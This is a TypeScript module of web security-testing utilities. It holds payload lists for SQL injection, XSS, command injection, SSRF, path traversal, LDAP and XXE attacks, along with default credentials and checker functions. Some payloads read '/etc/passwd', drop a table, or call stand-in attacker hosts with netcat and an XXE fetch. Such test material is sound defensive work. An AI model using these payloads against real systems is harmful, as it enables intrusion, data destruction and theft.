// Security testing utilities

export interface SecurityTestResult {
  testName: string;
  passed: boolean;
  message: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
}

// Common SQL injection payloads
export const SQL_INJECTION_PAYLOADS = [
  "' OR '1'='1",
  "'; DROP TABLE users--",
  "' UNION SELECT * FROM users--",
  "1' OR '1'='1",
  "admin'--",
  "' OR 1=1--",
  "' OR 'a'='a",
];

// XSS payloads
export const XSS_PAYLOADS = [
  '<script>alert("XSS")</script>',
  '<img src=x onerror=alert("XSS")>',
  '<svg onload=alert("XSS")>',
  'javascript:alert("XSS")',
  '<iframe src="javascript:alert(\'XSS\')"></iframe>',
  '<body onload=alert("XSS")>',
  '<input onfocus=alert("XSS") autofocus>',
];

// Command injection payloads
export const COMMAND_INJECTION_PAYLOADS = [
  '; ls -la',
  '| cat /etc/passwd',
  '&& whoami',
  '`id`',
  '$(whoami)',
  '; cat /etc/passwd',
  '| nc attacker.com 4444',
];

// SSRF payloads
export const SSRF_PAYLOADS = [
  'http://localhost:22',
  'http://127.0.0.1:3306',
  'file:///etc/passwd',
  'http://169.254.169.254/latest/meta-data/',
  'http://[::1]:22',
  'http://localhost/admin',
];

// Path traversal payloads
export const PATH_TRAVERSAL_PAYLOADS = [
  '../../../etc/passwd',
  '..\\..\\..\\windows\\system32\\config\\sam',
  '....//....//etc/passwd',
  '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
  '..%2F..%2F..%2Fetc%2Fpasswd',
];

// Default credentials to test
export const DEFAULT_CREDENTIALS = [
  { username: 'admin', password: 'admin' },
  { username: 'admin', password: 'password' },
  { username: 'root', password: 'root' },
  { username: 'test', password: 'test' },
  { username: 'user', password: 'user' },
  { username: 'administrator', password: 'administrator' },
];

// Files that shouldn't be publicly accessible
export const SENSITIVE_FILES = [
  '/.env',
  '/.git/config',
  '/package.json',
  '/web.config',
  '/.htaccess',
  '/backup.sql',
  '/config.json',
  '/.env.local',
  '/.env.production',
  '/docker-compose.yml',
  '/.gitignore',
];

// Security headers to check for
export const REQUIRED_SECURITY_HEADERS = [
  'x-content-type-options',
  'x-frame-options',
  'strict-transport-security',
  'content-security-policy',
];

// Open redirect test payloads
export const OPEN_REDIRECT_PAYLOADS = [
  'http://evil.com',
  'https://attacker.com',
  '//evil.com',
  'javascript:alert(1)',
  'data:text/html,<script>alert(1)</script>',
  'http://evil.com@localhost:3000',
];

// Common redirect parameter names
export const REDIRECT_PARAMS = ['redirect', 'return', 'url', 'next', 'goto', 'returnUrl', 'return_to'];

// Dangerous file extensions
export const DANGEROUS_FILE_EXTENSIONS = [
  '.php', '.jsp', '.asp', '.aspx', '.py', '.rb', '.pl', '.sh', '.bat', '.cmd',
  '.exe', '.dll', '.so', '.dylib', '.jar', '.war',
];

// LDAP injection payloads
export const LDAP_INJECTION_PAYLOADS = [
  '*)(&',
  '*))%00',
  '*)(|(user=*',
  'admin)(&(password=*',
  '*)(uid=*))(|(uid=*',
];

// XXE payloads
export const XXE_PAYLOADS = [
  `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`,
  `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.com/steal">]><foo>&xxe;</foo>`,
];

// Check if response leaks sensitive info
export function containsSensitiveInfo(content: string): boolean {
  const sensitivePatterns = [
    /sql.*error/i,
    /database.*error/i,
    /mysql.*error/i,
    /postgresql.*error/i,
    /stack trace/i,
    /at\s+\w+\.\w+/,
    /C:\\|D:\\|\/home\/|\/var\/www/,
    /SELECT|FROM|WHERE|INSERT/i,
  ];

  return sensitivePatterns.some(pattern => pattern.test(content));
}

// Check if URL has sensitive params
export function urlContainsSensitiveData(url: string): boolean {
  const sensitiveParams = ['password', 'token', 'secret', 'key', 'api_key', 'auth'];
  return sensitiveParams.some(param => url.toLowerCase().includes(param));
}

// Validate security headers
export function validateSecurityHeaders(headers: Record<string, string>): SecurityTestResult[] {
  const results: SecurityTestResult[] = [];

  if (headers['server'] && /\d+\.\d+/.test(headers['server'])) {
    results.push({
      testName: 'Server version exposure',
      passed: false,
      message: `Server version exposed: ${headers['server']}`,
      severity: 'medium',
    });
  }

  if (headers['x-powered-by']) {
    results.push({
      testName: 'X-Powered-By header',
      passed: false,
      message: `X-Powered-By header exposed: ${headers['x-powered-by']}`,
      severity: 'low',
    });
  }

  const missingHeaders = REQUIRED_SECURITY_HEADERS.filter(
    header => !headers[header]
  );

  if (missingHeaders.length > 0) {
    results.push({
      testName: 'Missing security headers',
      passed: false,
      message: `Missing headers: ${missingHeaders.join(', ')}`,
      severity: 'medium',
    });
  }

  return results;
}

// Check if clickjacking is possible
export function allowsClickjacking(headers: Record<string, string>): boolean {
  const xFrameOptions = headers['x-frame-options']?.toLowerCase();
  const csp = headers['content-security-policy']?.toLowerCase();
  
  if (xFrameOptions === 'deny' || xFrameOptions === 'sameorigin') {
    return false;
  }
  
  if (csp && csp.includes('frame-ancestors')) {
    return false;
  }
  
  return true; // vulnerable
}

// Check if redirect URL is safe
export function isSafeRedirect(url: string, allowedDomains: string[]): boolean {
  try {
    const urlObj = new URL(url);
    const hostname = urlObj.hostname;
    
    return allowedDomains.some(domain => 
      hostname === domain || hostname.endsWith(`.${domain}`)
    );
  } catch {
    return false;
  }
}

// Check if file extension is dangerous
export function isDangerousFileExtension(filename: string): boolean {
  const ext = filename.toLowerCase().substring(filename.lastIndexOf('.'));
  return DANGEROUS_FILE_EXTENSIONS.includes(ext);
}

// Check if cookie is secure
export function isSecureCookie(cookie: {
  name: string;
  httpOnly?: boolean;
  secure?: boolean;
  sameSite?: 'Strict' | 'Lax' | 'None';
}): boolean {
  const isSessionCookie = cookie.name.includes('session') || 
                         cookie.name.includes('auth') || 
                         cookie.name.includes('token');
  
  if (isSessionCookie && !cookie.httpOnly) {
    return false;
  }
  
  return true;
}

